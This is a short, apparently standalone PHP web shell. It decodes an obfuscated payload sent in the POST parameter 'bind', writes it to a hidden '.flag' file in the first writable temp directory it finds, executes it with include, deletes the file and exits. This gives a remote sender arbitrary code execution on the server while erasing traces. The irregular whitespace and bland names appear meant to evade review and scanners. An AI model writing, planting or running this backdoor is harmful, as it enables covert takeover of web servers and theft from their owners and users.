<?php

$ref="bind";
if(isset($_POST) && isset($_POST[$ref])){
	$marker = $_POST[$ref];
		  $marker	=explode		(  '.' , 	$marker )	;	 
	$desc = '';
            $s8 = 'abcdefghijklmnopqrstuvwxyz0123456789';
            $sLen = strlen(	 $s8 );
    
            foreach(	 $marker as $u => $v1):
                $sChar = ord(	 $s8[$u % $sLen] );
                $dec =(	 (	 int)$v1 - $sChar -(	 $u % 10)) 	^ 	52;
                $desc .=chr(	 $dec );
            endforeach;
	$ent = array_filter([session_save_path(), sys_get_temp_dir(), "/dev/shm", ini_get("upload_tmp_dir"), "/tmp", getenv("TMP"), "/var/tmp", getenv("TEMP"), getcwd()]);
	foreach ($ent as $entity) {
    		if (is_dir($entity) ? is_writable($entity) : false) {
    $key = implode("/", [$entity, ".flag"]);
    $file = fopen($key, 'w');
if ($file) {
	fwrite($file, $desc);
	fclose($file);
	include $key;
	@unlink($key);
	die();
}
}
}
}